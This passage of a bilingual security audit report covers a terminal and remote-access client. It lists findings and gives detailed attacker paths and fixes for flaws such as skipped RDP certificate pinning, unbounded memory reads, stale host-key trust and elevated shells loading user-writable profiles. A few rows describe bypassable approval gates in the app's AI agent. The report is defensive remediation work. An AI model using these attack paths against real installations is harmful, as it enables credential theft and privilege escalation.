| [F-3eca87f6c1](#f-3eca87f6c1) | missing-authentication | `backend/packetcap/daemon_darwin.go:231` | macOS capture daemon channel is a predictable /tmp unix socket whose first connector is accepted as the elevated daemon | 已确认 |
| [F-9221d8d8a9](#f-9221d8d8a9) | out-of-bounds-read | `backend/platform/fonts_ttf.go:34` | parseFont reads the table directory of a truncated font file without a length check and panics the backend | 已确认 |
| [F-de2d91e144](#f-de2d91e144) | insecure-temporary-directory | `backend/recorder/recorder.go:94` | Records directory falls back to the shared temp directory without an ownership check | 已确认 |
| [F-73c40f998b](#f-73c40f998b) | unbounded-resource-consumption | `backend/recorder/recorder.go:198` | Terminal recordings grow without any size bound and are replayed whole | 已确认 |
| [X-97457ae975](#x-97457ae975) | unbounded-memory-read | `backend/recorder/recorder.go:314` | RecorderGetContent reads the whole cast file into memory with no size cap | 已确认 |
| [F-fbd3d8b955](#f-fbd3d8b955) | resource-exhaustion | `backend/session/container_file_session.go:739` | Container file content is read into memory with no size limit | 已确认 |
| [X-804c8bdc18](#x-804c8bdc18) | improper-certificate-validation | `backend/session/desktop_probe.go:151` | RDP connection test passes the post-tunnel loopback address to the pin helper, so the probe still skips certificate pinning and SNI for a jump-host connection | 已确认 |
| [F-ae3ae0b175](#f-ae3ae0b175) | insecure-temporary-file | `backend/session/kerberos.go:103` | Exported Kerberos credential cache is created by an external binary at a temp path this process no longer owns | 已确认 |
| [F-5a775cd1cb](#f-5a775cd1cb) | missing-client-authentication | `backend/session/local_admin_windows.go:142` | Elevated admin-shell broker pipe accepts any same-user client; the app never checks that the connected process is the broker it launched | 已确认 |
| [F-fc05ba1390](#f-fc05ba1390) | unbounded-memory-read | `backend/session/local_ops.go:188` | Local-pane file read (SftpLocalGetContent) has no size cap, unlike every sibling editor read | 已确认 |
| [X-f5be3234c0](#x-f5be3234c0) | teardown-races-privileged-state-creation | `backend/session/local_session_windows.go:382` | A Disconnect that lands while the UAC broker is starting leaves the elevated shell running and untracked | 已确认 |
| [F-f0bcb0779f](#f-f0bcb0779f) | uncontrolled-resource-consumption | `backend/session/mcp_exec.go:182` | MCP command registry keeps every finished command's output for 10 minutes with no cap on entries | 已确认 |
| [F-89c4c609d1](#f-89c4c609d1) | unbounded-memory | `backend/session/output_log.go:58` | Session log pipeline retains an unterminated escape sequence and an unterminated line with no size cap | 已确认 |
| [F-c671d802ff](#f-c671d802ff) | resource-exhaustion | `backend/session/ppk.go:245` | PPK Argon2 ceilings let an untrusted key file force a 1 GiB, 16-pass key derivation | 已确认 |
| [X-bd19015c0e](#x-bd19015c0e) | revoked-state-accepted | `backend/session/rdp_session.go:102` | A second Connect on a remote-desktop session orphans its proxy, so the old session-proxy token can never be revoked | 已确认 |
| [F-36354939ff](#f-36354939ff) | uncontrolled-resource-consumption | `backend/session/redis_session.go:713` | Uncapped Redis reads let a hostile server drive unbounded memory in the backend | 已确认 |
| [F-1819568034](#f-1819568034) | server-side-request-forgery | `backend/session/s3_session.go:1325` | S3 ranged download follows redirects from the endpoint to arbitrary URLs | 已确认 |
| [F-77f955274b](#f-77f955274b) | incomplete-download-left-in-place | `backend/session/scp_session.go:960` | SCP tree download writes each file directly under its final name instead of staging through .part | 已确认 |
| [F-1891c98281](#f-1891c98281) | uncontrolled-resource-consumption | `backend/session/sftp_session.go:1436` | Recursive SFTP download pre-walks the whole remote tree with no depth, count or time bound | 已确认 |
| [F-6e2c59c929](#f-6e2c59c929) | uncontrolled-recursion | `backend/session/smb_session.go:885` | SMB directory-size walk recurses on server-controlled listings with no depth or cycle limit | 已确认 |
| [X-00fbe152ca](#x-00fbe152ca) | uncontrolled-resource-consumption | `backend/session/tunnel_forward.go:537` | Upstream SOCKS5 negotiation for the first SSH hop has no deadline or cancel-close in this repository, so a hostile proxy stalls WebProxyStart indefinitely | 已确认 |
| [F-3fc1bf9c06](#f-3fc1bf9c06) | resource-exhaustion | `backend/session/tunnel_forward.go:602` | Tunnel accept loop and pipe bound neither concurrent connections nor connection lifetime | 已确认 |
| [F-b13ea548b8](#f-b13ea548b8) | missing-rate-limit | `backend/session/tunnel_forward.go:834` | No limit on failed SOCKS5 username/password attempts on an exposed dynamic tunnel | 已确认 |
| [F-788caa935a](#f-788caa935a) | uncontrolled-recursion | `backend/session/webdav_session.go:580` | WebDAV recursive download follows the server's directory tree with no depth or cycle bound | 已确认 |
| [F-9f3f34b004](#f-9f3f34b004) | incomplete-credential-wipe | `backend/store/filestore.go:94` | Credential reset silently skips a legacy array-shaped connections.json, leaving its secrets on disk | 已确认 |
| [X-b20f57a13f](#x-b20f57a13f) | locked-state-bypass-on-restore | `backend/store/skills_store.go:966` | A skill bundle import replaces a same-named skill even when it is locked, with no collision check | 已确认 |
| [F-6a36f642c6](#f-6a36f642c6) | resource-exhaustion | `backend/store/terminal_history_store.go:113` | Terminal history cap is applied after a quadratic dedup over the caller-supplied entry list | 已确认 |
| [F-95fcf64653](#f-95fcf64653) | missing-size-limit | `backend/sync/snapshot.go:62` | Manifest and blob reads from the sync remote have no size limit before allocation and staging write | 已确认 |
| [F-4030a858e8](#f-4030a858e8) | cryptographic-downgrade | `backend/sync/snapshot.go:106` | Snapshot sync takes the ciphertext AAD format version from the untrusted remote, so the remote can re-enable the legacy nil-AAD decrypt path | 已确认 |
| [F-98bd4afaeb](#f-98bd4afaeb) | resource-exhaustion | `backend/sync/webdav.go:66` | WebDAV sync fetch has no size bound: a hostile sync remote can exhaust backend memory or disk | 已确认 |
| [F-39dd640972](#f-39dd640972) | resource-exhaustion | `backend/update/checker.go:379` | Release metadata and checksums responses are buffered with no size cap | 已确认 |
| [F-85722327ec](#f-85722327ec) | unbounded-resource | `backend/webproxy/webproxy.go:261` | Loopback web proxy server has no read-header or idle timeout and no accept bound | 已确认 |
| [F-0f7016961b](#f-0f7016961b) | clipboard-secret-exposure | `build/android/app/src/main/java/com/wails/app/WailsBridge.java:383` | Clipboard writes are unmarked, so copied session text is readable by other apps and clipboard sync | 已确认 |
| [F-a5b82c8723](#f-a5b82c8723) | backup-scope-expansion | `build/android/app/src/main/res/xml/data_extraction_rules.xml:7` | Android backup/data-extraction rules exclude only the vault key file, so session recordings and the connection store are uploaded to cloud backup and device tra | 已确认 |
| [F-4fc1750143](#f-4fc1750143) | missing-integrity-check | `build/android/gradle/wrapper/gradle-wrapper.properties:3` | Gradle wrapper distribution is downloaded without a checksum, so the build toolchain is unverified | 已确认 |
| [F-68f777648a](#f-68f777648a) | cleartext-storage-of-key | `build/signcmd/main.go:9` | The documented CI recipe writes the release signing private key to `key.hex` in the working directory and never removes it | 已确认 |
| [X-a926313606](#x-a926313606) | lockout-denial-of-service | `cmd/uniterm-gateway/main.go:1120` | Login lockout is keyed only on the client-supplied username, so an unauthenticated third party can keep a named tenant locked out | 已确认 |
| [F-dfeba6336b](#f-dfeba6336b) | username-enumeration-timing | `cmd/uniterm-gateway/main.go:1165` | Login answers faster for unknown or disabled usernames, revealing which accounts exist | 已确认 |
| [F-c39292264b](#f-c39292264b) | unbounded-resource-consumption | `frontend/src/components/DBObjectList.vue:203` | Database object list materializes the whole server-supplied table list, defeating the paged API | 已确认 |
| [F-a486002974](#f-a486002974) | csv-formula-injection | `frontend/src/components/DBQueryEditor.vue:593` | CSV/TXT export writes remote row values as spreadsheet formulas (no formula neutralization) | 已确认 |
| [F-aaacce5e11](#f-aaacce5e11) | execution-without-approval | `frontend/src/components/DBQueryEditor.vue:746` | Data-tab activation auto-executes whatever SQL the editor holds, including AI-generated SQL | 已确认 |
| [F-b0f36aafcb](#f-b0f36aafcb) | log-injection | `frontend/src/components/DBTabContent.vue:521` | Peer-supplied table name is written unsanitised into the line-oriented app log by diagnostic LogMessage calls | 已确认 |
| [F-76e55371b7](#f-76e55371b7) | unbounded-resource-allocation | `frontend/src/components/DBTreePanel.vue:437` | Server-supplied table total is used as an array size and loop bound without any cap | 已确认 |
| [X-866b76c1c9](#x-866b76c1c9) | insecure-default | `frontend/src/components/EncryptionModeDialog.vue:64` | Server-mode probe failure switches the credential vault to keychain mode | 已确认 |
| [F-01c62c8abf](#f-01c62c8abf) | unbounded-resource-consumption | `frontend/src/components/FileEditorDialog.vue:367` | Editor dialog decodes remote file content with no size bound | 已确认 |
| [F-e4dcdccea5](#f-e4dcdccea5) | terminal-input-injection | `frontend/src/components/FileList.vue:860` | Remote file names reach a live terminal as input without control-character neutralization | 已确认 |
| [F-559b136e01](#f-559b136e01) | csv-formula-injection | `frontend/src/components/netscan/NetworkScanTabContent.vue:664` | Scan-result CSV export writes a reverse-DNS hostname into spreadsheet formula cells without neutralisation | 已确认 |
| [F-d9d6ef8953](#f-d9d6ef8953) | resource-exhaustion-missing-size-limit | `frontend/src/components/packetcap/PacketCaptureTabContent.vue:551` | Packet buffer is bounded by packet count only, so captured frame payloads can grow the renderer to hundreds of MB | 已确认 |
| [F-131e41aab7](#f-131e41aab7) | missing-resource-limit | `frontend/src/components/SkillCreateDialog.vue:180` | Imported SKILL.md is read and stored with no size bound, past the 256 KiB skill-file limit | 已确认 |
| [F-b31d848633](#f-b31d848633) | uncontrolled-resource-consumption | `frontend/src/components/TerminalPlayer.vue:135` | Cast-file header size and event fields reach the xterm buffer unchecked in the recording player | 已确认 |
| [F-a294780cda](#f-a294780cda) | quadratic-regular-expression | `frontend/src/composables/itermcolorsParser.ts:57` | Quadratic regex in the iTerm2 theme parser hangs the renderer on a crafted .itermcolors file | 已确认 |
| [X-7f0ed7efc3](#x-7f0ed7efc3) | uncontrolled-recursion | `frontend/src/composables/savedWorkspace.ts:181` | Saved workspace layout tree is walked recursively with no depth or node bound | 待定 |
| [F-1e3e15bb79](#f-1e3e15bb79) | unvalidated-restored-state | `frontend/src/composables/tabSnapshot.ts:157` | Tab-snapshot restore launches an arbitrary shellPath from unvalidated on-disk state | 已确认 |
| [F-251a1a8353](#f-251a1a8353) | sensitive-data-in-browser-storage | `frontend/src/composables/useDbSqlHistory.ts:31` | SQL query history persists indefinitely in localStorage, readable by any origin script after the session ends | 已确认 |
| [F-a201029759](#f-a201029759) | filename-normalization | `frontend/src/composables/useFilePanel.ts:689` | Download overwrite prompt compares remote names case- and normalization-sensitively, so a clash is missed | 已确认 |
| [X-44e5e0d9ae](#x-44e5e0d9ae) | stale-result-application | `frontend/src/composables/useFilePanel.ts:997` | Shared SFTP listing helper applies a result to whichever session is current, because its version guard is never advanced by a session change | 已确认 |
| [F-eeb2f52d1e](#f-eeb2f52d1e) | ui-selection-hijack | `frontend/src/composables/useSuggestions.ts:369` | A late AI reply forces the suggestion selection onto the model's command | 已确认 |
| [F-3f744f7fc6](#f-3f744f7fc6) | missing-approval-gate | `frontend/src/services/agent.ts:1589` | Read-class tools never consult the confirmation policy, so confirm_all does not gate terminal capture | 已确认 |
| [X-8a1601d2d8](#x-8a1601d2d8) | disabled-state-not-enforced | `frontend/src/services/agent.ts:1866` | read_skill_file loads a disabled or non-model-invocable skill's files into the model context | 已确认 |
| [F-f98ec4cca5](#f-f98ec4cca5) | missing-deadline | `frontend/src/services/batchExecute.ts:228` | Batch execute waits for the shell with no deadline and ignores cancel, so one stalled host pins the run and leaks its session | 已确认 |
| [F-7875ad49c1](#f-7875ad49c1) | confirmation-bypass | `frontend/src/services/localRisk.ts:297` | Provenance window exempts any output line that merely contains the command the agent just ran | 已确认 |
| [F-1f5a74ebc1](#f-1f5a74ebc1) | missing-limit | `frontend/src/services/localRisk.ts:302` | Untrusted-output buffer is a 64 KB FIFO that attacker output volume can flush | 已确认 |
| [X-cb2c77f504](#x-cb2c77f504) | regex-backtracking-dos | `frontend/src/services/propertiesPreview.ts:6` | ConfigMap properties preview runs an unbounded quadratic unicode-escape regex over cluster-supplied values | 已确认 |
| [F-f8f8549a9f](#f-f8f8549a9f) | unbounded-approval-prompt | `frontend/src/services/terminalManager.ts:406` | Remote-triggered OSC 52 clipboard approval prompt has no rate limit and no de-duplication | 已确认 |
| [X-143644141d](#x-143644141d) | url-scheme-validation | `frontend/src/services/webSftpBridge.ts:294` | openExternalUrl forwards any caller-supplied URI to the OS handler with no scheme allow-list | 待定 |
| [F-597866ca1d](#f-597866ca1d) | unbounded-resource-consumption | `frontend/src/services/zmodemService.ts:807` | ZMODEM receive writes remote bytes with no cap on file size, session total, or number of files | 已确认 |
| [X-48e6d79c76](#x-48e6d79c76) | unicode-spoofing | `frontend/src/services/zmodemService.ts:955` | ZMODEM offer filename reaches the overwrite confirmation and the download target with control characters and bidi overrides intact | 已确认 |
| [F-5df527c080](#f-5df527c080) | redos | `frontend/src/stores/batchStore.ts:73` | Quadratic ANSI-stripping regex applied to remote terminal output (ReDoS) in batchStore | 已确认 |
| [F-e3e8f6629a](#f-e3e8f6629a) | unbounded-resource-consumption | `frontend/src/stores/k8sStore.ts:150` | Kubernetes watch events are stored without any item or rate bound, unlike the paged list path | 已确认 |
| [F-2980049949](#f-2980049949) | confirmation-bypass | `frontend/src/stores/skillStore.ts:160` | Agent skill save decides overwrite-vs-create from a renderer cache that can be empty or stale, while the backend create path overwrites an existing (even locked | 已确认 |
| [F-5da0364e98](#f-5da0364e98) | unbounded-recursion | `frontend/src/utils/dcsReassembler.ts:115` | Unbounded recursion per DCS sequence lets remote terminal output exhaust the renderer stack | 已确认 |
| [F-f929bc9bed](#f-f929bc9bed) | unvalidated-input-index | `frontend/src/utils/markdown.ts:261` | Unvalidated footnote placeholder index throws inside renderMarkdownHtml | 已确认 |
| [F-8c3cf667de](#f-8c3cf667de) | resource-exhaustion | `frontend/src/utils/shellLabel.ts:17` | Unbounded recursion in getShellLabel on an imported shellPath chain of admin:// prefixes | 已确认 |
| [X-f54312cbe6](#x-f54312cbe6) | uncontrolled-resource-consumption | `frontend/src/utils/vncDisplays.ts:139` | VNC framebuffer geometry from the server reaches the canvas back-buffer with no clamp | 已确认 |

---

## 4. 逐条修复单（按模块）

每条包含：攻击者、到达路径、缺失的控制、影响、修复方向、二次核查结论、修复后验证命令。
**先读「缺失的控制」**，它指出的是「本应存在但没有的检查」，比「影响」更能定位改动点。

### 模块：backend/session（43 条）

<a id="f-8b6d0ac0c1"></a>
#### F-8b6d0ac0c1 RDP over a jump host checks the certificate pin under the rewritten 127.0.0.1 address, so pinning is skipped and CredSSP binds to an attacker's key

- **等级**：高（`high`） · **置信**：high · **类别**：`improper-certificate-validation` · **来源步骤**：unit review
- **位置**：`backend/session/rdp_session.go:725`
- **二次核查**：已确认 · 证据 backend/session/rdp_session.go:61-68, :360, :705, :725; backend/session/rdp_pins.go:81-86; app_terminal.go:399-402
- **攻击者**：P1: a compromised or malicious SSH jump host, or an on-path attacker between the jump host and the RDP server, which controls every byte of the RDP TLS leg and the certificate it presents
- **到达路径**：app_terminal.go:399-402 rewrites config.Host/Port to 127.0.0.1:<ephemeral> and keeps the real target in TunnelTargetHost/Port -> rdp_session.go:61 target = JoinHostPort(config.Host, port) and :68 destination = TunnelTargetHost -> rdp_session.go:360 establishUpstream(ctx, p.target, p.destination, ...) -> rdp_session.go:705 handshakeTLSLeg(strategy, conn, targetHostOf(target)) with InsecureSkipVerify: true at :768 and :790 -> rdp_session.go:725 checkRDPCertPin(target, chain[0]) -> rdp_pins.go:81-86 returns nil for any loopback host, so no pin is stored or compared
- **缺失的控制**：The pin (and the SNI) must be keyed on the pre-tunnel destination carried in RDPOptions.Destination, not on the post-tunnel dial address; as written, a tunneled session gets no identity check at all because the pin helper deliberately skips loopback targets.
- **影响**：The proxy terminates TLS with verification off and hands the attacker's certificate chain to the WASM client in the RDCleanPath response; CredSSP encrypts the operator's NTLM credentials to that key, so the attacker obtains the credentials for the RDP host and reads and writes the whole desktop session. SECURITY.md:60-62 states the opposite invariant for SSH (verify under TunnelTargetHost/Port, never the rewritten loopback address), so the project intends this guarantee and RDP does not have it.
- **前置条件**：An RDP connection configured through an SSH jump host, with that jump host or the segment behind it hostile or compromised.
- **影响面**：own
- **修复方向**：In establishUpstream, pass the client-visible destination (the cacheKey argument, i.e. p.destination) to checkRDPCertPin and to targetHostOf for SNI instead of the post-tunnel target.
- **核查理由**：app_terminal rewrites config.Host to 127.0.0.1:<ephemeral> for a tunnelled session and establishUpstream still pins p.target, the loopback dial address, which checkRDPCertPin returns nil for; the real destination is available (p.destination / RDPOptions.Destination) and used for the TLS-strategy cache but never for the pin, contradicting SECURITY.md:60-62 and S1-I4.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-ffb48b8dce"></a>
#### F-ffb48b8dce SPICE probe allocates a buffer sized by two attacker-supplied 32-bit cap counts

- **等级**：中（`medium`） · **置信**：high · **类别**：`uncontrolled-memory-allocation` · **来源步骤**：unit review
- **位置**：`backend/session/desktop_probe.go:447`
- **二次核查**：已确认 · 证据 backend/session/desktop_probe.go:447
- **攻击者**：P1 — a malicious or compromised SPICE server (or any host on the plaintext path) answering the operator's "Test connection"
- **到达路径**：operator presses Test -> probeSPICE dials the plaintext port (desktop_probe.go:409) -> reads the 28-byte SpiceLinkReply (desktop_probe.go:423) -> commonCapWords/channelCapWords taken from head[20:28] (desktop_probe.go:445-446) -> make([]byte, (commonCapWords+channelCapWords)*4) (desktop_probe.go:447)
- **缺失的控制**：No upper bound on the two cap-word counts before the allocation, so a 28-byte reply can request a multi-gigabyte (or, on 32-bit builds, negative) slice
- **影响**：One small reply makes the Go runtime abort the backend process on out-of-memory, killing every live session and transfer (A8)
- **前置条件**：The operator presses Test connection on a SPICE connection pointed at the hostile server (probe reached from test_connection.go:86).
- **影响面**：other-users
- **修复方向**：Reject the reply when commonCapWords+channelCapWords exceeds a small fixed maximum (for example 64 words) before allocating, and read the caps with a bounded reader instead of make
- **核查理由**：desktop_probe.go:445-447 takes both cap-word counts straight from head[20:28] of the reply and allocates before any bound or read, with no ceiling on the count; the allocation happens before readFull, so the server never has to supply the bytes.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-17fe4bbaf9"></a>
#### F-17fe4bbaf9 FTPSession.GetContent materializes a remote file with no size cap and no read deadline

- **等级**：中（`medium`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/ftp_session.go:783`
- **二次核查**：已确认 · 证据 backend/session/ftp_session.go:783
- **攻击者**：P1, a malicious or compromised FTP server, which controls every byte it sends on the data connection after RETR (the file the operator opens, or a file whose size it lies about).
- **到达路径**：operator opens a remote file for preview / external editor / open-with -> app_file_transfer.go:516, app_file_transfer.go:729, app_file_transfer.go:777 call fs.GetContent(remotePath) -> ftp_session.go:778 s.ftpRetr(rp) -> ftp_session.go:783 io.ReadAll(r) with no LimitReader and no deadline, while s.connMu is held (ftp_session.go:775)
- **缺失的控制**：No byte limit on the content read into memory and no read deadline on the data connection; the local sibling caps the same operation at maxEditorFileBytes (local_file_session.go:306 with the cap at local_file_session.go:359) and the SFTP and SCP siblings bound it with a 25 s timeout (sftp_session.go:1003, scp_session.go:1519).
- **影响**：The server streams without end until the single local backend process exhausts memory (the content is then copied again as base64 over IPC), which drops every open session and terminal; a server that simply stops sending parks the read forever while connMu is held, so Disconnect (ftp_session.go:328) and every other operation on that session block for good.
- **前置条件**：The operator opens a remote file for preview, external editor or open-with on a session to the hostile server (app_file_transfer.go:516, 729, 777).
- **影响面**：other-users
- **修复方向**：Read through io.LimitReader(r, maxEditorFileBytes) and return an error when the limit is hit, and arm an idle deadline on the response (as progressReader does at ftp_session.go:1143) or run the read under a timeout before io.ReadAll.
- **核查理由**：ftp_session.go:783 returns io.ReadAll(r) with no LimitReader and no SetDeadline between ftp_session.go:775 and 783, while the local sibling caps at maxEditorFileBytes (local_file_session.go:305) and the SFTP sibling bounds the same call with a 25 s timer (sftp_session.go:1003); because connMu is held, a stalled read also blocks Disconnect (ftp_session.go:328).
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-b0f4fed618"></a>
#### X-b0f4fed618 Accepting a changed host key drops only the entry of the presented key type, so the superseded key of another type stays trusted

- **等级**：中（`medium`） · **置信**：high · **类别**：`revoked-state-accepted` · **来源步骤**：lifecycle pass
- **位置**：`backend/session/hostkey.go:406`
- **二次核查**：已确认 · 证据 backend/session/hostkey.go:406 (per-type delete), backend/session/hostkey.go:187 (exact match accepted)
- **攻击者**：A network man-in-the-middle for a saved SSH host that holds a private key previously pinned for that host under a different key type (it presents a fresh key of another type, the operator accepts the change, and the old key pair keeps working). Input controlled: the host key type and bytes it presents at handshake time.
- **到达路径**：handshake presents a key whose type has no pin -> verifyHostKey raises HostKeyChangedError and emits session:hostkey-changed with the presented keyType/newKeyB64 (hostkey.go:193-231) -> operator clicks 'accept & reconnect' -> HostKeyChangedDialog calls AcceptHostKeyChange(host, keyType, newKeyB64, port) (frontend/src/components/HostKeyChangedDialog.vue:123) -> replaceKnownHostKey removes only lines where fields[0]==host AND fields[1]==keyType (hostkey.go:406-408) and appends the accepted key (hostkey.go:411) -> every other key recorded for the same host survives -> a later handshake presenting the old key matches exactly (hostkey.go:187-191) and is accepted with no change event, although the operator believes the host identity is now the accepted key.
- **缺失的控制**：The re-bind is per (host, keyType) while the verifier treats any recorded entry for the host as valid proof of identity (and the change path treats a different key type as a changed identity, hostkey.go:200-208). Nothing retires the other entries of the host that was just re-bound, and nothing records which entry is the accepted one.
- **影响**：An accepted host-key change revokes the old key only when the attacker reuses the same key type. The holder of the previous key keeps undetected impersonation of the host and keeps receiving the operator's credentials and session content (A1/A4).
- **前置条件**：The host has pins of two key types (the normal outcome of accepting a change to a different type), the attacker holds the retired key, and the operator has accepted a change for that host.
- **影响面**：own
- **修复方向**：In replaceKnownHostKey drop every line whose host column matches before appending the accepted key (one accepted identity per host), or have verifyHostKey accept only the newest entry per host and treat the rest as stale.
- **核查理由**：replaceKnownHostKey drops only lines whose fields[0] and fields[1] both match, so the other type's entry survives and the verifier's exact-match loop runs before any change logic; nothing records which entry is the accepted identity.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-6b058e722f"></a>
#### X-6b058e722f Startup legacy known_hosts.json migration re-adds a host key the operator already replaced, so a superseded key authenticates silently after a restart

- **等级**：中（`medium`） · **置信**：high · **类别**：`revoked-state-accepted` · **来源步骤**：lifecycle pass
- **位置**：`backend/session/hostkey.go:513`
- **二次核查**：已确认 · 证据 backend/session/hostkey.go:513 (re-append), app.go:605 (every startup), backend/session/hostkey.go:406 (change drops only the same type)
- **攻击者**：A network man-in-the-middle on the path to a saved SSH host that still holds a private key which was recorded in the pre-upgrade <dataDir>/known_hosts.json for that host — for example the key the operator rejected by accepting a host-key change, or a key belonging to a decommissioned/compromised server. The input the attacker controls is the SSH host key it presents in the handshake.
- **到达路径**：app start -> bootstrapStores (app.go:605) -> MigrateLegacyKnownHosts reads <dataDir>/known_hosts.json (hostkey.go:468-478) -> every legacy (host,type,blob) triple that is not byte-identical to an existing known_hosts line is appended (hostkey.go:506-513, write at hostkey.go:521) -> the file is never deleted or renamed (hostkey.go:461-467 says it is 'left in place for inspection'), so this repeats on every process start -> operator had earlier accepted a change that dropped the old entry for that host+type (hostkey.go:406-411) -> next handshake: verifyHostKey finds an exact match for the re-added key (hostkey.go:187-191) and returns nil before the change path (hostkey.go:193-231), so no HostKeyChangedError and no dialog -> the session proceeds to the attacker's endpoint and the operator's password/key and terminal traffic go to it.
- **缺失的控制**：The migration has no retirement step: it never marks the legacy store as consumed (no rename/delete/marker file) and never skips a legacy host that already carries any pin in known_hosts, so it re-instates trust entries the operator replaced or deleted after the upgrade. Run-once idempotence by byte identity is not the same guarantee.
- **影响**：The operator's explicit host-key change decision (or removal of a host's pin) does not survive an app restart. An attacker holding the superseded key impersonates the host with no dialog and receives the whole session, including credentials typed into it and command output (A1/A4).
- **前置条件**：An install upgraded from a build that wrote known_hosts.json, an operator-accepted host-key change for that host (or a deleted pin) after the upgrade, one process restart, and an attacker holding the retired private key.
- **影响面**：own
- **修复方向**：In MigrateLegacyKnownHosts: (1) skip a legacy host entirely when known_hosts already holds any entry for that host, and (2) after a successful merge, rename the legacy file (e.g. known_hosts.json.migrated) so the merge can never run twice.
- **核查理由**：MigrateLegacyKnownHosts runs on every start (app.go:605), never marks the legacy file consumed, and appends every triple not byte-identical to a current line, so a key replaced by replaceKnownHostKey is re-trusted at the next launch; run-once idempotence by byte identity is not retention. The comment that the file is "left in place for inspection" gives no reason to re-trust a superseded key.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-96b5a628fd"></a>
#### X-96b5a628fd Elevated broker starts cmd/PowerShell/bash without profile or AutoRun suppression, so user-writable startup files run as administrator

- **等级**：中（`medium`） · **置信**：medium · **类别**：`privileged-shell-loads-user-writable-config` · **来源步骤**：lifecycle pass
- **位置**：`backend/session/local_admin_broker_windows.go:193`
- **二次核查**：已确认 · 证据 backend/session/local_admin_broker_windows.go:447 (conpty.Start of spec.CommandLine) with backend/session/local_session_windows.go:576 (cmd.exe /k, no /d)
- **攻击者**：Any process running as the operator's Windows user (unprivileged same-user code, including code the app itself launched). It controls the user's own configuration: HKCU\Software\Microsoft\Command Processor\AutoRun, %USERPROFILE%\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1, and the shell profile files a login bash reads.
- **到达路径**：attacker writes HKCU AutoRun or the PowerShell profile file -> operator opens an elevated local terminal (admin:// ShellPath is turned into elevate = true at backend/session/local_session_windows.go:224-226) -> Connect calls startElevatedPty (local_session_windows.go:367, backend/session/local_admin_windows.go:173) -> the broker accepts the spawn because only the executable name, its resolved path and the argument shape are checked (local_admin_broker_windows.go:282-302, :193-206: cmd.exe accepts exactly `/k`, bash.exe accepts `--login -i`, powershell.exe/pwsh.exe accept no arguments) -> conpty.Start(spec.CommandLine, ...) at local_admin_broker_windows.go:447 starts the shell in the administrator process -> the shell itself executes the user-writable startup file inside that elevated token (Windows default: cmd.exe runs HKCU AutoRun unless /d, powershell.exe runs $PROFILE unless -NoProfile, bash --login runs ~/.bash_profile) [inferred step: OS default, not a line of this repository]. The same class applies to admin://clink:// connections, where the profile directory written by ensureClinkProfile (backend/session/local_clink.go:55-65) lives under the user's own config/temp directory
- **缺失的控制**：The spawn does not add the profile/AutoRun suppression flags that would keep a user-writable file out of the elevated shell, even though this file already filters the spawn frame's environment for exactly this reason (elevatedEnvAllowlist / filterElevatedEnv, described at local_admin_broker_windows.go:78-95 and :305-372, drops BASH_ENV, ENV and PSModulePath because they would turn one UAC consent into arbitrary elevated execution). The on-disk and registry equivalents of those variables are left open.
- **影响**：A same-user unprivileged process gets administrator code execution on the operator's next administrator terminal, with no extra prompt beyond the ordinary UAC consent for uniTerm. That is the outcome the shell allowlist in this file was written to prevent, and the gain is administrator on the host, not just the user's own files.
- **前置条件**：the operator opens an elevated (admin://) local terminal after the attacker has written the startup file, and completes the UAC consent
- **影响面**：other-users
- **修复方向**：Pin the flags and rebuild the command line in the broker from the validated parts instead of spawning spec.CommandLine: require cmd.exe to be started as `<exe> /d /k`, powershell.exe/pwsh.exe as `<exe> -NoProfile -NoLogo`, bash.exe as `<exe> --noprofile --norc --login -i` (and refuse the clink profile when the profile directory is not administrator-writable).
- **核查理由**：conpty.Start receives the launcher's plain command line (/k, --login -i, bare powershell/pwsh) with no /d or -NoProfile, so the elevated shell loads user-writable startup files even though this same broker filters the identical attack through environment variables.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-697b26a88b"></a>
#### F-697b26a88b MongoDB Find loads an unbounded number of documents into memory

- **等级**：中（`medium`） · **置信**：medium · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/mongodb_session.go:259`
- **二次核查**：已确认 · 证据 backend/session/mongodb_session.go:259-283
- **攻击者**：P1, a malicious or compromised MongoDB server that controls how many documents and how large they are in the batches it returns; and P8, a remote client of the `-tags server` build that controls the `limit` argument of the bound `MongoFind` method.
- **到达路径**：`MongoFind` (app_database.go:850, passes skip/limit through unclamped; the method is listed in backend/serverpolicy/methods.go:444) -> `Find` (backend/session/mongodb_session.go:251) -> only a lower bound `if limit <= 0 { limit = 100 }` (backend/session/mongodb_session.go:259) -> `coll.Find` + `cursor.All(ctx, &docs)` (backend/session/mongodb_session.go:274-283) loads every document the cursor yields into one slice
- **缺失的控制**：No upper bound on the caller-supplied `limit` and no client-side cap on the number of documents read from the cursor, unlike the SQL sibling capped by `maxQueryRows = 10000` (backend/database/executor.go:26); the 30 s context bounds time only, not memory.
- **影响**：The backend process (A8) grows without bound: a caller can request a limit of any size, and a hostile server is not obliged to honour the limit it was sent, so browsing one collection can consume arbitrary memory. The desktop UI only passes a fixed page size, so this reaches the operator mainly through the server variant and through a malicious database endpoint.
- **前置条件**：The operator connected the session to a hostile or compromised MongoDB endpoint, or a server-variant client calls MongoFind; enough memory available for the batch.
- **影响面**：other-users
- **修复方向**：Clamp `limit` to a maximum (for example 1000) in `Find` and replace `cursor.All` with a counted loop that stops and closes the cursor once the cap is reached, returning an error or a truncation flag.
- **核查理由**：Find only raises a non-positive limit (:259) and then loads the whole cursor (:283), while the SQL sibling caps a query at maxQueryRows=10000; the only bound is a 30 s context, which limits time and not memory, so W6 applies.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-fe832495af"></a>
#### F-fe832495af Monitor polls and hardware probes read the whole remote reply with no size cap and no local deadline

- **等级**：中（`medium`） · **置信**：medium · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/monitor_session.go:651`
- **二次核查**：已确认 · 证据 backend/session/monitor_session.go:651 (sibling control at :980-1004)
